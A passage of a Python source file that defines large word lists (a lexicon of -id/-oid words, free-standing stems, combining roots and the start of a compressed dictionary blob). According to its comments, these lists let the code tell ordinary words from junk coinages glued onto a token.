    "lycodoid lycoperdoid lycosid lyctid lygaeid lymantriid lymnaeid "
    "lymphadenoid lymphoid lymphomatoid lyncid lyonetiid lyraid lyrid "
    "macraucheniid macrauchenioid macropinacoid macropyramid macrotherioid "
    "macrourid macruroid mactroid madid madrid maeandrinoid maeandroid "
    "magnetoid maid maiid maioid malacanthid malacoid malarioid malayoid "
    "maleinoid mammilloid mammoid manatoid mandibulohyoid manid mantid "
    "mantispid mantoid marasmoid marcid mareotid margarodid marid masarid "
    "masaridid masjid maskoid mastodontoid mastoid matroid mattoid meconioid "
    "mediacid medicaid medusoid megachilid megalosauroid megatherioid "
    "megatheroid megazooid melanochroid melanoid meloid melolonthid membracid "
    "membranoid meningotyphoid meniscoid mentohyoid mercurid meriquinoid "
    "meriquinonoid merismoid mermaid merulioid mesameboid mesethmoid "
    "mesocoracoid mesopterygoid mesosigmoid mesostomid metaconid metacoracoid "
    "metalloid metapterygoid meteoroid methid microgranitoid micrometeoroid "
    "micropterygid microscopid microzooid mid migrainoid milkmaid "
    "mineralocorticoid mineraloid minimacid mirid misdid mislaid mispaid "
    "missaid mixoploid mnioid moid molluscoid moloid molossoid monacanthid "
    "monacid monactinellid mongolioid mongoloid monilioid monoacid monoamid "
    "monocentrid monocentroid monocleid monocytoid monoglycerid monograptid "
    "monohybrid monoid monoploid monopoloid monoprionid monopteroid monorchid "
    "monticuliporoid moravid morbid mordellid mordelloid moringuid moringuoid "
    "mormyrid mormyroid morosauroid moruloid mosasaurid mosasauroid "
    "motacillid mucid mucinoid mucoid mucorioid mugiloid muid mujtahid mullid "
    "mulloid multicuspid multifid muphrid muraenid muraenoid murexid muricid "
    "muricoid murid muroid murshid muscid muscoid musjid mustelid musteloid "
    "mutillid mycelioid myceloid mycetoid mycetophilid mycodermatoid "
    "mycodesmoid mycoid myctophid myeloid myelomatoid mygalid mygaloid "
    "myliobatid myliobatoid mylohyoid mymarid myoid myoproteid myrmecoid "
    "myrmecophagoid myrmicid myrmicoid mysid mysoid mytilid mytiloid "
    "myxedematoid myxinoid myxoid myzostomid naevoid naid nanoid "
    "naphthalenoid nasethmoid naticoid naucorid nauplioid nautiloid navaid "
    "naviculoid neanderthaloid nebalioid negritoid negroid negroloid nematoid "
    "nematozooid nemertid nemertoid nephelinitoid nepheloid nephroid "
    "nephrotyphoid nereid neritoid nervid neuroid neuropteroid nevoid nid "
    "niobid nitid nitidulid nitrid nitritoid noctuid noctuoid nonacid nonaid "
    "nonalkaloid noncolloid noncrinoid nondendroid nonfervid nonfluid "
    "nonfrigid nonfuroid nonliquid nonlucid nonpaid nonproteid nonrigid "
    "nonskid nonsolid nonsteroid nonvalid nonviscid nonvoid notacanthid "
    "notacanthoid notharctid notidanid notidanoid notodontid notodontoid "
    "notommatid notonectid notopterid notopteroid novemfid nucleocapsid "
    "nucleoid nucleoloid nucleosid nuculid nuculoid nummulitoid nursemaid "
    "nurserymaid nycteribiid nymphalid nymphid obdeltoid obeliskoid obomegoid "
    "obovoid obtusifid occipitoatloid occipitoaxoid occipitohyoid "
    "occipitomastoid occipitosphenoid oceanid oceloid ochroid octaeterid "
    "octahedroid octaploid octocotyloid octofid octoid octoploid oculinid "
    "oculinoid ocypodoid odacoid odontoid oecoid oedemerid oestrid oestroid "
    "oid oidioid olecranoid olenid olethreutid olid oligomyoid omegoid "
    "omohyoid omphaloid oniscoid onlaid onychoid ooid ootid ootocoid oozoid "
    "oozooid opalinid opaloid ophicephaloid ophichthyoid ophidioid ophioid "
    "ophionid ophiuchid ophiurid ophiuroid opioid opisthotonoid opsonoid "
    "opuntioid orbitosphenoid orchestiid orchid oreodontoid organoid oribatid "
    "ornithoid ornithomimid orrhoid ortalid orthid orthoceratoid "
    "orthopinacoid orthopteroid orthopyramid oryssid osseoalbuminoid "
    "osseomucoid osteoglossid osteoglossoid osteoid osteomatoid ostomatid "
    "ostracioid ostracoid ostreoid otarioid otiorhynchid outbid outbraid "
    "outchid outdid outlaid outsaid outslid outstaid ovaloid ovatodeltoid "
    "overbid overdid overflorid overlaid overpaid overrid overrigid oversaid "
    "overslid overstaid overtimid ovid ovoid ovomucoid ovorhomboid oxacid "
    "oxalamid oxaluramid oxamid oxid oxyacid oxychlorid oxyhaloid oxyrhynchid "
    "oxyrrhynchid oxysulfid oxysulphid oxyurid ozonid pachydermatoid "
    "pachydermoid pagurid paguroid paid palaeechinoid palaemonid palaemonoid "
    "palaeolithoid palaeoniscid palaeoniscoid palaeotherioid palaeotheroid "
    "palatopterygoid palechinoid paleolithoid palinurid palinuroid pallid "
    "palmatifid palmelloid pancreatoid panorpid papilionid papilionoid "
    "paraboloid paracondyloid paraconid paraffinoid paramastoid paramid "
    "paranoid parasitoid parasphenoid parathyroid paratoloid paratyphoid "
    "parethmoid parietomastoid parietosphenoid parlormaid parmelioid "
    "parorchid parotid parotoid passalid patellaroid patelloid paussid pavid "
    "pecopteroid pectinid pectinoid pedatifid pediculid pediculoid pegamoid "
    "pegasid pegasoid pegmatoid pelecoid pellagroid pellucid pelobatid "
    "pelobatoid pelodytid pelodytoid peloid pelomedusid pelomedusoid pelopid "
    "peltatifid pemphigoid peneid pennatifid pennatulid pennatuloid pentacid "
    "pentacrinoid pentadactyloid pentafid pentagonoid pentagrid pentahedroid "
    "pentamerid pentameroid pentaploid pentastomoid pentatomid pentosid "
    "peponid peptid peptonoid peracid perameloid percid percoid peregrinoid "
    "perfervid pericycloid peridinid periodid perioecid peripatoid "
    "perisphinctoid peritrochoid perlid peroxid peroxyacid perozonid perseid "
    "petalodontid petalodontoid petaloid petrohyoid petromastoid "
    "petromyzontoid petrosphenoid pezizoid phacochoerid phacochoeroid phacoid "
    "phacopid phalaenopsid phalangid phalangiid phalloid pharyngotyphoid "
    "phasianid phasianoid phasmatid phasmatoid phasmid phasmoid phenoloid "
    "phenoxid philanthid philopterid phleboid phlegmonoid phlyctenoid phocid "
    "phocoid phoenicid phoenicopteroid pholadid pholadoid pholcid pholcoid "
    "phorid phoronid phorozooid phosphid phospholipid phragmoid phryganeid "
    "phryganeoid phrynid phrynoid phthalid phthinoid phugoid phycocolloid "
    "phyllocarid phyllocladioid phylloid phyllostomatoid phyllozooid phymatid "
    "phymatoid physcioid physeteroid physid phytoid phytoptid picoid pierid "
    "pinacoid pinakoid pinguid pinnatifid pintid piperidid piperoid pipid "
    "piproid pipunculid piscid piscioid pistillid pistilloid pithecanthropid "
    "pithecanthropoid pithecoid pittoid pityroid placentoid placid "
    "placodermoid placoganoid placoid plaid planarioid planetoid planorboid "
    "planuloid plasmid plasmoid plastid plastinoid platinoid platoid "
    "platycephaloid platymyoid platysomid plecopterid plerocercoid "
    "plesiosauroid plethodontid pleuracanthoid pleuroceroid pleuroid "
    "pleuronectid pleuronectoid pleurotomarioid pleurotomid pleurotomoid "
    "pleurotyphoid plotosid plumatellid plumatelloid pluricuspid "
    "pneumotyphoid podurid polarid polaroid pollinoid polyacid polybrid "
    "polybromid polyctenid polygonoid polyhedroid polyhybrid polymixiid "
    "polymyoid polynemid polynemoid polynoid polyodontoid polyploid polypoid "
    "polyporoid polypterid polypteroid polystichoid polysulphid "
    "polysuspensoid polyzooid pomacentrid pomacentroid pomatomid pompilid "
    "pompiloid ponerid poneroid pongid porcellanid poritoid porphyroid "
    "porpitoid porteacid portunid postarytenoid postcarotid postethmoid "
    "postglenoid posthyoid postmastoid postpaid postparotid postscarlatinoid "
    "postsigmoid postsphenoid posttrapezoid posttyphoid postvarioloid "
    "postxiphoid postxyphoid potlid praecoracoid praefervid praesphenoid "
    "prasoid preacid prebid precerebroid prechoroid precondyloid precoracoid "
    "prefervid preglenoid prehominid premorbid prepaid presaid presphenoid "
    "prethyroid pretyphoid prevalid prevoid priacanthid priapulid priapuloid "
    "prionid prismatoid prismoid probenecid procellarid procercoid "
    "procoracoid proctotrypid proctotrypoid productid productoid proetid "
    "proglottid progravid proplastid prosethmoid proteid proteosaurid "
    "protephemeroid prothalloid protid protoblattoid protococcoid protoconid "
    "protoconulid protonegroid protonematoid protopyramid protorosauroid "
    "protoxid psalloid psaloid psammocharid pseudamoeboid pseudoacid "
    "pseudoalkaloid pseudoameboid pseudoanthropoid pseudocandid "
    "pseudocarcinoid pseudoinvalid pseudomucoid pseudotyphoid psid "
    "psiloceratid psocid psoroid psychid psychoid psyllid pteraspid pteridoid "
    "pterodactylid pterodactyloid pteroid pteromalid pterophorid pteropid "
    "pterygoid pterygosphenoid ptinid ptinoid ptychoparid ptychopariid "
    "puccinoid pulicid pulicoid pupoid purpuroid puruloid putid putrid pycnid "
    "pycnodontoid pycnogonid pycnogonoid pygidid pygmoid pyoid pyralid "
    "pyralidid pyraloid pyramid pyramidellid pyramidoid pyramoid pyranoid "
    "pyrenoid pyrethroid pyritoid pyroacid pyroid pyrosomoid pyroxenoid "
    "pyruloid pythonid pythonoid qaid qid quadrantid quadricrescentoid "
    "quadricuspid quadrifid quadrihybrid quartzoid quid quinoid quinonoid "
    "quinquefid quinquepetaloid quotid rabid racemoid raid raioid ramessid "
    "rancid ranid raphidiid rapid raucid reavoid rebid rebraid receptaculitid "
    "receptaculitoid rectosigmoid redid redodid reduviid reduvioid reeledid "
    "reforbid refreid refroid rehid reid relaid remorid repaid reptiloid "
    "resaid resid resinoid retinochorioid retinoid retromastoid retrothyroid "
    "retroxiphoid rhabdoid rhagionid rhagonoid rhamphoid rheumatismoid "
    "rheumatoid rhinoceroid rhinocerotoid rhinolophid rhipiphorid "
    "rhizocephalid rhizoid rhizomorphoid rhodesoid rhomboganoid rhomboid "
    "rhynchonelloid rhynconellid rid rigid rissoid roid rorid roscid rostroid "
    "rubeoloid rudistid ruvid sabellid sabelloid saccharocolloid saccharoid "
    "saccomyid saccomyoid sacrocotyloid safawid saffarid sagittariid sagittid "
    "sagittoid said saiid saiyid salamandroid salangid saldid salmonid "
    "salmonoid salpid salpingopterygoid salpoid salticid samanid samaroid "
    "sangfroid sansculottid sapid sarcocystoid sarcoid sarcomatoid "
    "sarcophagid sarcoptid sarcosporid sargonid sassanid satellitoid "
    "satelloid saturniid satyrid sauroid sauropsid sayid sayyid scabid "
    "scabrid scaphitoid scaphoid scapoid scapulocoracoid scarabaeid "
    "scarabaeidoid scarabaeoid scaraboid scarid scarlatinoid scaroid "
    "scatophagid scatophagoid scelidosauroid schistoid schizoid schoolmaid "
    "sciaenid sciaenoid sciarid scincid scincidoid scincoid scirrhoid "
    "scissurellid sciurid sciuroid sclereid sclerogenoid scleroid sclerotioid "
    "sclerotoid scolecid scolecoid scoliid scolopendrelloid scolopendrid "
    "scolopendroid scolytid scolytoid scomberoid scombrid scombroid scopelid "
    "scopeloid scorpaenid scorpaenoid scorpiid scorpioid scorpionid "
    "sculptorid scutellerid scyllaroid scyllioid scylliorhinoid scyphistomoid "
    "scyphomedusoid scytonematoid sectroid seid selachoid seleucid selfsaid "
    "semiacid semiarid semibifid semicolloid semicycloid semifluid semiliquid "
    "semiovaloid semiovoid semipellucid semiperoid semipetaloid semiputrid "
    "semiquinquefid semirigid semisolid semitorpid semiviscid sempervirid "
    "senecioid sepaloid sepioid sepsid septemfid sermonoid serofluid "
    "serpentid serpentinoid serpentoid serphid serphoid serpulid serpuloid "
    "serranid serranoid sertularioid sertularoid sesamoid setarid setuid "
    "sexfid sexifid shahid shopmaid sialid sialoid sid siganid sigillarid "
    "sigillarioid sigillaroid sigmoid silaginoid silphid silurid siluroid "
    "simiid simioid simuliid simulioid sinigrosid sinuatopinnatifid sinusoid "
    "siphoid siphonariid siphonognathid siphonozooid sipid sipunculid "
    "sipunculoid sirenoid siricid sistroid sivatherioid skid skidlid slid "
    "sloid sminthurid sodamid soffarid solanoid solenoid solenostomid "
    "solenostomoid solid solifugid soliquid solpugid soothsaid sorbosid "
    "sordid soredioid soricid soricoid spaid spalacid sparid sparoid "
    "spatangoid speltoid spermatid spermatoid spermatozoid sphecid sphecoid "
    "sphegid sphenethmoid sphenoethmoid sphenoid sphenopsid spheroid sphindid "
    "sphingid sphingoid sphygmoid sphyraenid sphyraenoid spinoglenoid spinoid "
    "spionid spiraloid spiriferid spiriferoid spiroid spitkid splachnoid "
    "splendid splenoid splenotyphoid spondylid spondylioid spondyloid "
    "spongillid spongoid sporangioid sporid sporocystid sporoid sporozoid "
    "sporozooid sporuloid spumoid squalid squaloid squamoid squamomastoid "
    "squamosphenoid squatinid squatinoid squid squillid squilloid staid "
    "stannid staphylinid stegosauroid steid stellerid stereid sterid "
    "sternocleidomastoid sternoclidomastoid sternocoracoid sternohyoid "
    "sternomastoid sternothyroid sternoxiphoid steroid stichid stid "
    "stigmarioid stigmatoid stolid strid strobiloid stromateid stromateoid "
    "stromatoporoid stromboid strongylid strongyloid strophoid strophomenid "
    "strophomenoid struthioid stupid sturnoid stylohyoid styloid stylomastoid "
    "stylomyloid stylopid stymphalid subacid subacrid subaid subalbid "
    "subarachnoid subarid subarytenoid subastragaloid subbifid subbromid "
    "subcandid subchorioid subchoroid subcoracoid subcuboid subcyanid "
    "subdeltoid subdendroid subdiscoid subdruid subfluid subganoid "
    "subgelatinoid subglenoid subgloboid subhalid subhumid subhyaloid "
    "subhyoid sublid submaid subovoid suboxid subpellucid subquinquefid "
    "subrhomboid subrigid subsolid subsphenoid subsulfid subsulphid subtepid "
    "subtorrid subtrapezoid subtrifid succinimid sucroacid suid sulfacid "
    "sulfid sulfoacid sulphacid sulphamid sulpharsenid sulphazid sulphid "
    "sulphoamid sulphobenzid sulphohaloid sulphonamid sulphoproteid sulphoxid "
    "superacid supercandid superfluid supersolid supersphenoid suprachorioid "
    "suprachoroid supracondyloid supraglenoid suprahyoid supramastoid "
    "sursolid suspensoid syconid syconoid sylid syllid sylphid sylviid "
    "symbranchoid symmetroid synapsid synaptid synarmogoid synergid "
    "syngnathid syngnathoid synochoid synodontid synodontoid syphilid "
    "syphiloid syrphid systemoid tabanid tabid tablemaid tabloid tachinid "
    "tactoid taenioid tailskid talcoid talonid taloscaphoid talpid talpoid "
    "tanagroid tannid tannoid tapiroid taqlid tarantulid tarsioid tarsonemid "
    "tartramid taurid tawhid taxpaid tayassuid teiid teioid tellinoid "
    "temporohyoid temporomastoid temporosphenoid tendomucoid tenebrionid "
    "tentaculoid tenthredinid tenthredinoid tepid teratoid terebellid "
    "terebelloid terebratulid terebratuloid termitid terpenoid tersulfid "
    "tersulphid tetanoid tetarconid tetartoconid tetartoid tetrabromid "
    "tetrachlorid tetracid tetractinellid tetragrid tetrahedroid tetrahydrid "
    "tetraiodid tetraonid tetraploid tetrapyramid tetrasulfid tetrasulphid "
    "tetraxonid tetrigid tetroxid tettigoniid thalassinid thalassinoid "
    "thalloid thanatoid thebaid thecoid theraphosid theraphosoid therapsid "
    "thereoid therevid theridiid theroid thiamid thioamid thiozonid thomisid "
    "thooid thripid thromboid thylakoid thynnid thyreoarytenoid thyreocolloid "
    "thyreohyoid thyreoid thyroarytenoid thyrocolloid thyrocricoid thyrohyoid "
    "thyroid thyrsoid tibioscaphoid tid tigroid timid tineid tineoid tingid "
    "tingitid tinoceratid tipulid tipuloid tiremaid toluid toroid torpid "
    "torrid tortricid tortricoid toruloid torvid toucanid toxicoid toxoid "
    "tracheid trachelomastoid trachinoid trachodontid trachypteroid "
    "trachytoid traguloid transcondyloid translucid transsolid trapezoid "
    "trappoid trematoid tremelloid trepid triacid triacontaeterid triakid "
    "triakisoctahedrid triamid triangulid trianguloid tribromid tribuloid "
    "trichinoid trichiurid trichiuroid trichlorid trichoid trichonotid "
    "trichopterygid trichostrongylid triconodontid triconodontoid tricuspid "
    "trid trifid triglid triglochid trigonid trigonoid trihalid trihybrid "
    "tringoid trinitrid triodontoid trionychid trionychoid trionychoideachid "
    "trioxid triozonid tripetaloid tripinnatifid triploid trisulfid "
    "trisulfoxid trisulphid trisulphoxid triterpenoid triticoid tritoconid "
    "tritonoid tritozooid triurid trochid trochoid trogonoid trombiculid "
    "trophozooid trypaneid trypetid tuberculid tuberculoid tuberoid tubificid "
    "tubiporid tubiporoid tuboid tubuliporid tubuliporoid tubulodermoid tumid "
    "tupaiid turbid turbinelloid turbinoid turdoid turgid turgoid turpid "
    "turritellid turritelloid tylosoid tympanomastoid typhlopid typhoid "
    "tyrannoid tyroglyphid tyroid ugroid uloborid uloid ultrarapid "
    "ultrasplendid umbelloid umbraid unafraid unavid unbid unbraid unbroid "
    "uncandid unchid underaid underbid underdid underhid underhousemaid "
    "underlaid underlid undermaid underpaid undid unduloid unfervid unflorid "
    "unfluid unforbid unfrigid ungainsaid ungrid unhid unhumid unicuspid "
    "uninlaid unintrepid unioid unionid unionoid unkid unlaid unlanguid unlid "
    "unliquid unlucid unmaid unmorbid unoverpaid unpaid unplacid unplaid "
    "unputrid unrancid unrepaid unrid unrigid unsaid unschizoid unsolid "
    "unsordid unsplendid unstaid unstupid unthrid untimid untorpid untorrid "
    "untumid unturbid unturgid unvalid unvivid unvoid upbid upbraid uplaid "
    "uprid upsiloid upupoid uraniid uredinoid ureid urocerid ursid ursoid "
    "usneoid utriculoid uvid vaccinoid valeramid valgoid valid valsoid vapid "
    "varanid varanoid varicelloid varicoid varioloid veddoid vegetoalkaloid "
    "ventripyramid verbid vermetid verrucarioid vesicosigmoid vespertilionid "
    "vespid vespoid vibioid vibraculoid vibrioid vidkid villoid viperid "
    "viperoid virginid virid viscid viscoid vitiligoid vitrinoid viverrid "
    "vivid vocoid void volutoid vombatid vorticellid vulpeculid wardmaid "
    "wardsmaid washmaid waylaid whid wid woodmaid xanthamid xanthid "
    "xanthochroid xanthrochroid xenopeltid xenopodid xenopodoid xenosaurid "
    "xenosauroid xiphiid xiphioid xiphoid xiphydriid xylinid xylocopid xyloid "
    "xylophagid xylosid xylostromatoid xyphoid xyrid yid youthheid "
    "yponomeutid ypsiloid zaphrentid zaphrentoid zebroid zeuglodontoid zincid "
    "zincoid ziphioid zirconoid zoanthid zoanthoid zoid zonitid zonoid "
    "zonurid zonuroid zooid zoophytoid zygaenid zygenid zygoid "
    "zygomaticosphenoid zygopterid zygotoid zymoid "
).split())
# Free-standing words and word-forming prefixes: a stem
# that is one of these is junk glued to the tail, never
# cover. Combining forms (astro-, cyto-, hydro- ...)
# are listed separately: they form ordinary scientific
# -oid words (astroid, hydroid, osteoid) through the
# lexicon, but a novel stem+oid/aid coinage on a
# combining form (astrooid, hydroaid) is junk-attached
# the same way.
_FREE_STEMS = frozenset((
    "actor admiral advisor airplane airport alpaca altar analyst angel ankle "
    "anti apple architect arm armadillo army arrow artery artist assistant "
    "audio author auto autumn avenue award baboon baby back bacon bag baker "
    "ball balloon banana bank barber basket bathroom battle beach bear beard "
    "beaver bed bedroom beef beer berry beyond bicycle bio biologist bird "
    "birthday bishop bison blacksmith blood boat body bomb bone book bottle "
    "boulevard bowl box boy brain bread breath bridge brother browser buffalo "
    "builder burger bus butcher butter butterfly cake calf camel camera candy "
    "cannon captain carpenter cashier castle cat cathedral cave cemetery "
    "chair championship chapel cheek cheese cheetah chemist cherry chest "
    "chick chicken child chimpanzee chin chipmunk chocolate chrono church "
    "cinema city clam clerk client cliff clock cloud coffee colonel "
    "competition composer computer concert conductor consultant convent cook "
    "cookie corporal counter country cow crab cream criminal crow cry crypto "
    "cup customer cyber dance dancer data daughter deer demi demon dentist "
    "desert designer detective developer devil dining director doctor dog "
    "doll dolphin donkey door dream driver drought duck eagle ear earth "
    "earthquake eco editor egg elbow electrician elephant elk engineer "
    "evening exhibition extra eye eyebrow eyelash factory falcon family "
    "famine farm farmer father festival field finger fire fish fisher fist "
    "flood floor flower foot forehead forest fork fox friend frog fruit "
    "funeral game garage garden garlic general geo geologist ghost gift "
    "giraffe girl glacier goat goose gorilla grape grass grave guanaco guard "
    "guest guide guinea gun hair ham hamster hand happy harbor hardware hare "
    "hawk heart hedgehog heel hello hemi hen hetero highway hill hip hippo "
    "historian holiday homo honey horse hospital host hostess hotel house "
    "hunter husband hyper icecream image inspector inter intra island jaguar "
    "jam jaw jeweler joint journey judge juice junk kangaroo key keyboard "
    "kidney king kitchen kite kiwi knee knife koala lake lamb lamp laugh "
    "lawyer leader leaf leg lemon lemur leopard letter library lightning lion "
    "lip liver living llama lobster lock lung macro magazine major man "
    "manager mango market match mathematician maxi meat mechanic medal mega "
    "melon member meta micro microscope milk mind miner mini missile "
    "monastery money monk monkey mono moon moose morning mosque mother "
    "motorcycle mountain mouse mouth multi murderer muscle museum music "
    "musician mussel mustache nail navy neck neighbor neo nerve network "
    "newspaper night non noodle nose nun nurse ocean octopus office officer "
    "olympics omni onion orange orangutan ostrich otter over owl owner oyster "
    "package painter palace palm panda panther park partner party passenger "
    "pasta patient peace peach pear penguin people pepper person pharmacist "
    "philosopher phone phono photo photographer physicist pig pigeon pilot "
    "pizza plate player plaza plum plumber poet police poly pope porcupine "
    "pork port potato pre price priest prince princess prisoner private prize "
    "producer product professor program programmer pseudo quasi queen rabbit "
    "raccoon race radio rain rainbow rat raven reporter restaurant retro rib "
    "rice river road robber robin rocket roof room rooster sailor saint salad "
    "salt sandwich satellite sausage school scientist scream screen sea seal "
    "second secretary semi sergeant server service session shark sheep ship "
    "shop shoulder shout shrimp shrine singer sister skin skull skunk sloth "
    "smile snake snow soda software soldier son song soul soup sparrow spine "
    "spirit spoon spring square squid squirrel stair star station steak "
    "stomach store storm story stranger stream street student sugar summer "
    "super surgeon suspect swan sweat sword synagogue system table tailor "
    "tank taxi tea teacher team tear tele telephone telescope television "
    "temple test theater thief thigh throat thumb thunder tiger today toe "
    "token tomato tomb tomorrow tongue tooth tourist tournament town toy "
    "train trans travel tree trophy truck tunnel turkey turtle typo ultra "
    "under user valley vegetable vein victim vicuna video village visitor "
    "voice volcano waist waiter waitress wall war warehouse watch water "
    "waterfall weapon wedding weekend whale whisper wife wind window wine "
    "winter witness wolf woman worker world wrist writer xeno yak yesterday "
    "yogurt zebra zoo "
).split())
# Short forms are lexical, not productive: the dictionary
# short tail (atmid, beid, boid, tumid, mid itself) is
# junk-prefix territory (676 two-letter prefixes glued
# to the token), so below six letters only the closed
# ordinary family earns cover.
_SHORT_ID_WORDS = frozenset((
    "kid", "bid", "did", "hid", "lid", "rid",
    "aid", "eid", "oid",
    "acid", "amid", "arid", "avid", "ibid", "grid",
    "quid", "skid", "slid", "void", "paid", "said",
    "laid", "maid", "raid",
    "algid", "aphid", "avoid", "braid", "bovid",
    "covid", "cupid", "droid", "druid", "fetid",
    "fluid", "gelid", "geoid", "humid", "hyoid",
    "lipid", "lucid", "lurid", "nitid", "ovoid",
    "plaid", "rabid", "rapid", "rigid", "solid",
    "squid", "staid", "tepid", "timid", "valid",
    "vapid", "vivid",
))
_ID_LEXICON = frozenset(
    word for word in _ID_LEXICON if len(word) >= 6
) | _SHORT_ID_WORDS
_FREE_STEMS = _FREE_STEMS | frozenset((
    "human", "planet", "insect", "lip", "first",
    "hearing", "band", "acid",
))
# Closed exceptions to stem2 eligibility: pinned ordinary
# words whose -oid/-aid stem is a free word (humanoid,
# planetoid, insectoid, lipoid, firstaid, bandaid,
# hearingaid). Every other free-stem coinage blocks,
# lexicon entry or not (elephantoid, systemoid,
# productoid, cameloid).
_STEM2_EXEMPT = frozenset((
    "humanoid", "planetoid", "insectoid", "lipoid",
    "firstaid", "bandaid", "hearingaid",
))
# Dictionary-level combining-form table: the standard
# Greek/Latin scientific roots, bare and -o forms
# (chron/chrono, cosm/cosmo, cyt/cyto, dendr/dendro,
# derm/dermato, gastr/gastro, hepat/hepato,
# immun/immuno, lith/litho, neur/neuro, phon/phono,
# phot/photo, pyr/pyro, rhin/rhino, scop, dys ...).
# A novel coinage on a combining root (chronaid,
# cosmaid, cytaid, scopoid) is junk-attached the same
# way as one on a free word; genuine lexicon words
# built on these roots (astroid, hydroid) still pass
# through the lexicon first.
_COMBINING_ROOTS = (
    "acr aden adip aer alg andr angi anthrop archae arthr astr "
    "audi bar bibli bronch cardi carp cephal cerebr chem chlor "
    "chol chondr chrom chron cosm crani crypt cyan cycl cyt "
    "dactyl dendr derm dermat dynam dys encephal endo enter "
    "entom erythr ethn gastr gen gloss glyc gon gyn haem hem "
    "hepat heter hist hom hydr hypn hyster ichthy immun isch "
    "kary kerat kin lact laryng leuk lith log lymph lys macr "
    "mamm melan mening mes metall metr micr morph myc myel "
    "narc nas necr nephr neur odont olig onc ophthalm ornith "
    "orth oste ot oxy pach pale path ped phag pharmac pharyng "
    "phil phleb phon phot phren physi phyt pneum pneumon pod "
    "poli prot pseud psych pyr rhin sarc scop seism som "
    "spermat sphen sphygm splen spor staphyl sten stere steth "
    "stom strept tach therm thorac thromb tox trache trich "
    "troph ur xanth xen xer zoo magneto mechano electro xero "
    "hydro ceph carcin pachy tachy sperma sperm gamet zyg "
    "blast plasm somat my spondyl cerebell cortic adren thyr "
    "pituit hypothalam amygdal hippocamp alveol pleur periton "
    "appendic cholecyst pancreat prostat uter ovar vagin "
    "cervic endometr myometr salping oophor orchid epididym "
    "enceph hygr lapar nyct blephar cheil chole colp cyst "
    "dacry desm didym episi galact gingiv gnath gonad "
    "gynaec hidr irid labi lacrim leiomy lept lingu "
    "mast myring omphal onych palat pelv pericard perine "
    "pyel pylor rect ren retin scler seb semin sial "
    "synov tendin testicul thym tonsill tympan "
    "ureter urethr vas ven vesic vulv acanth actin "
    # Full combining-form inventory (review 6414423300):
    # ambi/ecto/ocul/phyc/phyll and the standard Greek/
    # Latin combining forms the first table missed,
    # generated bare/+o/+a below, not per variant.
    "ambi amphi ana apo cata dia dis ect ena epi eso exo "
    "fibr ger gero geront mero mis ocul opisth phyc phyll "
    "allo anem anth arachno balne bathy brachy brady bry "
    "bucc caen calc capn caud cerc chalco chion chrys chyl "
    "cine cirr clad cleist clin cocc coel col conch copr "
    "corac cric crin cry cten deca deut dextr dipl dips "
    "disc dolich drom echin embry ergat erg eu galact gam "
    "gloss gluc gymn gyr halo hapl heli hemi hept hex hier "
    "hipp hol home hyal hyl hymen hyp ide idi infra intra "
    "kine klept lampr later leiomy lign limn lip loc loph "
    "malac meg megal mel men mes met meteor mit muc mult "
    "myrmec myx nan nemat neutr noct nom nos not nucle oec "
    "oen ombr om oneir onomat oph ops opt organ osm ov ox "
    "paed palae pale palin pan pant papyr par pariet "
    "parthen pelag pent petr phac phae phall phaner phen "
    "phe phor phos phren phyl phys pic pil pin pisc plag "
    "plan plat plei ple plesi pli plio pod poikil poly por "
    "post prae proct pros prote pter ptyal pulm py quadr "
    "quasi radi rhabd rhe rhiz rhod sapr saur scaph schiz "
    "scot scyph selen semi ser sesqui sider sin somat "
    "sphaer sphen spher splanchn spor steat sthen stich "
    "stomat strobil styl supr syphil syring taeni taph "
    "taut tax techn tel terat tetr thalass thanat the thi "
    "thym thyro toc tom ton top tox trach trachy trem trep "
    "tric trig trin trip trist trit troch troglo trop tub "
    "typ typhl uran urin vagin varic ventricul verm vibr "
    "vin vir visc viv xyl"
    # Assimilating and vowel-final combining roots
    # (review 6415990908): syn- assimilates to sym-/
    # syl-/sys- before labial/liquid/sibilant onsets
    # (sympathy, syllable, system), and iso-/oo-/zo-
    # are vowel-final combining roots whose bare/+o/+a
    # paradigm is generated below like every root.
    " syn iso oo zo"
).split()
_COMBINING_STEMS = frozenset(
    form
    for root in _COMBINING_ROOTS
    for form in (root, root + "o", root + "a")
    if len(form) >= 3
) | frozenset(
    # syn- assimilation paradigm, generated by the
    # same bare/+o/+a morphology, not per variant.
    form
    for root in ("sym", "syl", "sys")
    for form in (root, root + "o", root + "a")
) | frozenset((
    "dermato", "entero", "hepato", "immuno", "pharmaco",
    "physio", "ambi", "ecto", "ena", "misa", "ocul",
    "phyc", "phyll", "opistho", "gero", "mero", "fibr",
))
# Dictionary-level free-word table for stem eligibility
# (B4-5-R2-R1-R2-R1-R1-R1): common English vocabulary
# at dictionary scale (52,569 words: frequency-ranked
# common English unioned with two common-word lists),
# front-coded + zlib + base85 so the table stays one
# auditable blob. A hand-kept stem subset is a
# default-open negative list -- every unlisted free
# stem (admin, login, account, company, government,
# alpha, car, ant, sun ...) earned cover through it.
# This table is the discriminator, in one place, for
# every fold.
_DICTIONARY_BLOB = (
"""c-
oYG>2{;a((Hdf&DR1n{Jn3207<kEs2ODAr@t8ySp~@6cUbEjcW<`_D5`Rdi2R>C|JdapN&b=EK9bwVuCSj~`>`t@^~bKM=iGkx_(
<yhW7mEp*N<KQk(95zzuSM{9n<iUboMXLkKORGn?C-
W`FUsie{ugv@y|`yRv$@Q+RF}A`EjV*>&M|ywd2RZ{&lQAvhrhRZ%FOGs@cBFUfqo!+3>Nybba}ejUP#0z3P0lcb{te82qpo&$!%
OX;<GgcAZJp*qcAn!e01s#24YhI{T)NtZsAr$Eg@U_VyurUIIR7_(=KQo&7ekSM){SJ<fIoX<6C(j>E0)?LXRlyv-kJpW8+6M_vL
hV8j(=_^_RQeb;|vJ#K4P+Zt84ffWCiT=UvKx~a#yvU{>SY_C|1#9sNgvP;_CZ~1p^55iuRf7{(xytfCJyz24E54-
%MKHxOYAIHZ2y|Y)_^5CoN!-
tzzHq+(R!^j_Yl@Gi5b5ngB^e<exzP@rvPR;Ofv=2>fy?HMkZu(>Yvd^6CzHP1ekBR*vJ9qfLU60L@Kk)R@hy8z8zp2XYi_^&-
M0v%UcDenSp0;ebWc%i#YfJn?)fN>#BEuuG=T#36doH$Z>UO+g2Q(8NqrJ;MnvXKG&p(v*6wZ8z2W+68UyS><>&%|K!(`0sR*R9^
<G`=%Iq>`J3EFxe?cGQG^C_%{eMmC(*ci6BywVYy*|zaLxAp&<WB=y7;*r;s4BWO^&-
